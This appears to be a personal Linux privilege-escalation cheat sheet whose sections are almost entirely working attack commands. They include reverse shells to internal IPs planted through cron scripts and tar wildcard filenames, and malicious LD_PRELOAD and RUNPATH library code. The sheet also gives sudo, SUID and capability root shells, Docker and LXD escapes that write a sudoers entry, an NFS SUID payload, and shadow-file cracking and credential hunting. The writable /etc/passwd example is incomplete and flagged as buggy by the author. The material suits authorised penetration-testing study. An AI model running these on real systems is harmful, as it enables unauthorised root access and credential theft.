# 🔝LinPeas-Flow
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

Linux Privilege Escalation

### PrivEsc Decision Workflow

> [!TLDR]
> **Identity → sudo → SUID/SGID and capabilities → cron/systemd → writable paths → credentials → containers/NFS → kernel last.**
> Treat every finding as a lead, not proof. Identify the execution context, the writable object, and the privilege boundary.

> [!CHECK] Validate a lead
> - [ ] Confirm identity and groups with `id` and `groups`.
> - [ ] Establish the exact privileged command, service, task, or binary.
> - [ ] Verify that your user can modify a required file, directory, environment variable, or configuration.
> - [ ] Prefer low-impact validation; leave kernel exploits until configuration-based paths are exhausted.
> - [ ] Verify any result with `id`, `id -u`, and `id -g`; record evidence and clean up lab artifacts.

---

### Quick Wins – Check These First

> [!EXAMPLE] Quick Wins
> ```bash
> # Who am I and what can I run as sudo?
> id && whoami
> sudo -l                    # List sudo permissions – look for NOPASSWD entries
> sudo -V                    # Version/context only; version alone does NOT prove vulnerability
> 
> # System info
> uname -a                   # Kernel version
> cat /etc/os-release        # OS version
> cat /proc/version
> hostname
> 
> # Check local users and groups
> cat /etc/passwd            # All users (look for UID 0 duplicates)
> cat /etc/shadow            # Hashes – only readable as root
> cat /etc/group
> getent passwd | awk -F: '$3 >= 1000 && $3 < 65534 { print $1 }'   # Likely regular users; distro-dependent
> ```

### SUID/SGID Binaries

> [!EXAMPLE] SUID/SGID Binaries
> ```bash
> # Find all SUID binaries – cross reference with GTFOBins
> find / -perm -u=s -type f 2>/dev/null
> find / -perm -g=s -type f 2>/dev/null
> 
> # Common exploitable SUID binaries:
> # find, vim, python, perl, nmap, awk, bash, cp, more, less, nano
> # → Check each at: https://gtfobins.github.io/
> 
> # Example: bash SUID
> bash -p    # Preserves elevated EUID only if bash was launched with effective UID 0
> 
> # Example: find SUID
> ./find . -exec /bin/sh -p \; -quit  # Only when ./find is the actual SUID-root binary
> ```

### Sudo Misconfigurations

> [!EXAMPLE] Sudo Misconfigurations
> ```bash
> # Check sudo -l output for patterns:
> # (ALL) NOPASSWD: /usr/bin/vim     → vim + GTFOBins
> # (ALL) NOPASSWD: /usr/bin/python3 → python subprocess
> # (ALL) NOPASSWD: /usr/bin/find    → find exec
> # (ALL) NOPASSWD: ALL              → full root access
> 
> # Example: sudo vim privesc
> sudo vim -c ':!/bin/bash'
> 
> # Example: sudo python3
> sudo python3 -c 'import os; os.system("/bin/bash")'
> 
> # Example: sudo find
> sudo find . -exec /bin/bash \; -quit
> 
> # CVE-2019-14287: fixed upstream in 1.8.28; distro backports and sudoers policy matter.
> sudo -u#-1 /bin/bash  # CVE-2019-14287: only if version AND sudoers Runas restrictions fit
> ```

### Cron Jobs

> [!EXAMPLE] Cron Jobs
> ```bash
> # Check cron jobs running as root
> cat /etc/crontab
> ls -la /etc/cron.*
> crontab -l
> crontab -l -u root         # If you can
> 
> # Check for cron job running a writable script
> # If /path/to/script.sh is world-writable and run by root:
> echo 'bash -i >& /dev/tcp/172.16.5.25/4444 0>&1' >> /path/to/script.sh
> chmod +x /path/to/script.sh
> 
> # Monitor processes to catch cron jobs in action
> # pspy is observational; it may miss short-lived processes and does not prove a writable execution path.
> pspy64    # Upload and run to watch processes without root
> watch -n 1 "ps aux"
> ```

### Capabilities

> [!EXAMPLE] Capabilities
> ```bash
> # Linux capabilities can grant elevated privileges without full SUID
> getcap -r / 2>/dev/null
> 
> # Dangerous capabilities:
> # cap_setuid is useful only when the file capability is effective for the process; confirm with getcap and test EUID.
> # cap_setuid+ep   → allows setuid (root privesc)
> # cap_net_raw     → raw socket access
> # cap_dac_override → bypass file permission checks
> 
> # Example: python3 with cap_setuid
> python3 -c "import os; os.setuid(0); os.system('/bin/bash')"
> ```

### Sensitive Files & Credentials

> [!EXAMPLE] Sensitive Files & Credentials
> ```bash
> # Search for passwords in config files
> grep -RniI "password" /etc/ 2>/dev/null
> grep -RniI "passwd" /var/www/ 2>/dev/null
> grep -RniI --include='*.conf' --include='*.php' --include='*.env' -E 'DB_PASS|db_password|secret|api_key' /home/ 2>/dev/null
> 
> # History files
> cat ~/.bash_history
> cat ~/.zsh_history
> cat ~/.mysql_history
> cat ~/.nano_history
> 
> # SSH keys
> find / \( -name id_rsa -o -name id_dsa -o -name id_ecdsa -o -name id_ed25519 \) -type f 2>/dev/null
> ls -la ~/.ssh/
> 
> # Web app config files – often contain DB credentials
> cat /var/www/html/wp-config.php       # WordPress
> cat /var/www/html/config.php
> cat /var/www/html/.env
> 
> # /etc/shadow crack (if readable)
> unshadow /etc/passwd /etc/shadow > hashes.txt
> # Hash mode depends on the actual hash format; -m 1800 is not universal (e.g. yescrypt differs)
> john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
> ```

### Kernel Exploits

> [!EXAMPLE] Kernel Exploits
> ```bash
> # Only use as last resort – kernel exploits can crash systems
> uname -a                   # Note exact kernel version
> searchsploit linux kernel <version>
> # Common: DirtyCow (3.x), PwnKit (CVE-2021-4034), DirtyPipe (5.8.0)
> 
> # PwnKit (CVE-2021-4034) – pkexec privesc
> # Upstream version numbers alone are not decisive; distros often backport security fixes.
> ls -la /usr/bin/pkexec
> # Download and run: https://github.com/ly4k/PwnKit
> 
> # Check for writable /etc/passwd (old-school)
> ls -la /etc/passwd
> # BUG: single quotes prevent $(openssl passwd hacked) from expanding; do not copy this as written.
> su newroot    # Password: hacked
> ```

### Automated Linux Enumeration

> [!EXAMPLE] Automated Linux Enumeration
> ```bash
> # LinPEAS – most comprehensive Linux enumeration script
> curl -L -o linpeas.sh https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh
> ./linpeas.sh | tee linpeas_out.txt
> # Check ./linpeas.sh -h for supported flags; options vary by release.
> 
> # LinEnum
> ./LinEnum.sh -s -k keyword -r report.txt
> 
> # Linux Smart Enumeration (lse)
> ./lse.sh -l1     # Level 1 - safe, non-destructive
> ./lse.sh -l2     # Level 2 - more checks
> 
> # linux-exploit-suggester – match kernel version to known exploits
> ./linux-exploit-suggester.sh
> ./linux-exploit-suggester-2.pl -k $(uname -r)
> 
> # pspy – monitor processes without root (catches cron jobs, scripts)
> ./pspy64
> ./pspy32    # 32-bit version
> ```

---

### PATH Hijacking

> [!EXAMPLE] PATH Hijacking & LD_PRELOAD
> ```bash
> # Check if any SUID binary or sudo command calls another binary using relative path
> # Step 1: Look at SUID binaries and trace what they execute
> strings /usr/local/bin/suid_binary | grep -v '/'     # Find relative calls (e.g., "service", "ps")
> strace -e execve /usr/local/bin/suid_binary 2>&1 | grep exec
> ltrace /usr/local/bin/suid_binary 2>&1 | grep execv
> 
> # Step 2: Check if PATH contains writable directory
> # A writable PATH directory alone is not enough: the privileged program must call a command by name and honour PATH.
> echo $PATH
> find / -type d -writable 2>/dev/null | head -20
> 
> # Step 3: Create malicious binary with same name in writable dir
> export PATH=/tmp:$PATH
> printf '#!/bin/sh\n/bin/sh -p\n' > /tmp/<binary_name>
> chmod +x /tmp/<binary_name>
> /usr/local/bin/suid_binary    # Only works if the program uses PATH and preserves the relevant privilege context
> 
> # Example: sudo env_keep allows LD_PRELOAD + vulnerable binary calls "service"
> # Check sudo -l output for env_keep:
> # Defaults        env_keep += LD_PRELOAD
> 
> # LD_PRELOAD abuse (when env_keep preserves LD_PRELOAD in sudo)
> # Requires sudo policy to preserve LD_PRELOAD and an allowed dynamically linked command; secure-execution may ignore it.
> cat > /tmp/shell.c << EOF
> #include <stdio.h>
> #include <sys/types.h>
> #include <stdlib.h>
> void _init() {
>     unsetenv("LD_PRELOAD");
>     setgid(0);
>     setuid(0);
>     system("/bin/bash");
> }
> EOF
> gcc -fPIC -shared -o /tmp/shell.so /tmp/shell.c -nostartfiles
> sudo LD_PRELOAD=/tmp/shell.so <any_sudo_allowed_command>
> ```

### Docker Group Escape

> [!EXAMPLE] Docker Group Escape
> ```bash
> # Docker daemon/socket access often implies host-root-equivalent control; verify access first.
> id | grep docker    # Confirm group membership
> docker ps           # Confirm docker access
> 
> # Mount host root filesystem into container and chroot
> docker run -v /:/mnt --rm -it alpine chroot /mnt sh
> 
> # Alternative: spawn root shell directly
> docker run --rm -it --privileged --pid=host alpine nsenter -t 1 -m -u -i -n -p -- bash
> 
> # Add your user to sudoers via container
> docker run -v /:/mnt --rm alpine sh -c 'echo "forend ALL=(ALL) NOPASSWD:ALL" >> /mnt/etc/sudoers'
> 
> # Check available images
> docker images
> 
> # GTFOBins reference: https://gtfobins.github.io/gtfobins/docker/
> ```

### LXD / LXC Group Escape

> [!EXAMPLE] LXD / LXC Group Escape
> ```bash
> # LXD/LXC group membership may grant powerful daemon control; verify socket/daemon access.
> id | grep lxd
> 
> # Method 1: Use pre-built alpine image
> # On attacker:
> git clone https://github.com/saghul/lxd-alpine-builder
> cd lxd-alpine-builder && bash build-alpine
> python3 -m http.server 80
> 
> # On target:
> wget http://172.16.5.200/alpine-v3.x-x86_64-*.tar.gz
> lxc image import ./alpine-v3.x-x86_64-*.tar.gz --alias alpine_img
> lxc init alpine_img privesc -c security.privileged=true
> lxc config device add privesc mydevice disk source=/ path=/mnt/root recursive=true
> lxc start privesc
> lxc exec privesc /bin/sh
> # Inside container (with host filesystem at /mnt/root)
> chroot /mnt/root bash
> whoami    # root!
> ```

### Wildcard Injection (Cron + tar/rsync)

> [!EXAMPLE] Wildcard Injection
> ```bash
> # If a cron job runs tar with wildcard in a directory you control:
> # e.g., root cron: cd /home/user && tar -czf backup.tar.gz *
> 
> # Create files whose names are interpreted as tar flags:
> echo '' > '--checkpoint=1'
> echo '' > '--checkpoint-action=exec=sh privesc.sh'
> echo 'bash -i >& /dev/tcp/172.16.5.200/4444 0>&1' > privesc.sh
> chmod +x privesc.sh
> # When tar runs with *, these filenames become arguments → shell executes as root
> 
> # Same technique for rsync wildcard:
> echo '' > '--rsh=bash privesc.sh'
> 
> # Check for vulnerable cron patterns:
> grep -r '\*' /etc/crontab /etc/cron.*/* 2>/dev/null
> ```

### NFS no_root_squash Exploitation

> [!EXAMPLE] NFS no_root_squash Exploitation
> ```bash
> # no_root_squash may let client root create root-owned files; exploitation also depends on export access, mount options, and target execution.
> # Step 1: From attacker machine, check exports
> showmount -e 172.16.5.25
> # Look for: /share *(rw,no_root_squash)
> 
> # Step 2: Mount the share on attacker machine as root
> sudo mkdir /mnt/nfs_exploit
> sudo mount -t nfs 172.16.5.25:/share /mnt/nfs_exploit -o nolock
> 
> # Step 3: Copy bash and set SUID (runs as root on target) prefer /bin/sh no complications
> sudo cp /bin/bash /mnt/nfs_exploit/bash_suid
> sudo chmod +s /mnt/nfs_exploit/bash_suid    # Set SUID as root
> 
> # Step 4: On target machine execute SUID bash
> ls -la /share/bash_suid    # Verify SUID bit is set
> /share/bash_suid -p        # -p preserves EUID = root!
> whoami    # root
> 
> # Alternative: create SUID C payload
> cat > /mnt/nfs_exploit/privesc.c << EOF
> #include <stdio.h>
  #include <stdlib.h>
  #include <unistd.h>
  #include <sys/types.h>
> int main() { setuid(0); setgid(0); system("/bin/bash"); return 0; }
> EOF
> gcc --static /mnt/nfs_exploit/privesc.c -o /mnt/nfs_exploit/privesc
> sudo chmod +s /mnt/nfs_exploit/privesc
> # On target:
> /share/privesc    # Spawns root shell
> ```

### Shared Library Hijacking

>[!EXAMPLE]
``` bash
# Shared Library Hijacking

## LD_PRELOAD + Sudo (Most Common)

# Check if vulnerable
sudo -l | grep LD_PRELOAD
# Look for: env_keep+=LD_PRELOAD

# Create malicious library
cat > /tmp/root.c << EOF
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
EOF

# Compile
gcc -fPIC -shared -o /tmp/root.so /tmp/root.c -nostartfiles

# Execute (use ANY sudo command you have access to)
#notee the apache restart is a root command  check root commands with sudo -l 
#somtimes its openssl or somthing you just borrowing the permisson of the root command to do stuff !!
sudo LD_PRELOAD=/tmp/root.so /usr/sbin/apache2 restart


```

---

### RUN PATH HIJACKING

>[!EXAMPLE]

```bash
# Find binaries with writable RUNPATH
readelf -d /usr/local/bin/<binary> | grep -i runpath

# If RUNPATH points to writable dir (e.g., /home/user/lib)
cat > /home/user/lib/libhack.c << EOF
#include <stdio.h>
#include <stdlib.h>
static void inject() __attribute__((constructor));
void inject() {
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash");
}
EOF

gcc -fPIC -shared -o /home/user/lib/libhack.so /home/user/lib/libhack.c
/usr/local/bin/<binary>    # Triggers library load
/tmp/bash -p               # Get root
```
---
### Writable /etc/ld.so.conf
>[!EXAMPLE]

```bash 
# Check permissions
ls -la /etc/ld.so.conf.d/

# If writable, add malicious path
echo "/tmp/libs" > /etc/ld.so.conf.d/00-exploit.conf
sudo ldconfig

# Place malicious library and trigger

```

>[!NOTE] worth adding!!! https://morgan-bin-bash.gitbook.io/linux-privilege-escalation/post-eploitation



---
> [!WARNING] Audit notes
> - These techniques are for explicitly authorized labs and assessments. Commands that alter `/etc/passwd`, create privileged payloads, abuse containers, or open reverse shells can materially affect a host.
> - Linux distributions frequently backport patches; kernel/package version strings alone can create false positives.
> - GTFOBins examples require the exact binary and matching sudo, SUID, capability, or permission condition.
> - The linked post-exploitation guide is a candidate reference, not a verified addition. Validate each technique against the target OS and scope before incorporating it.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

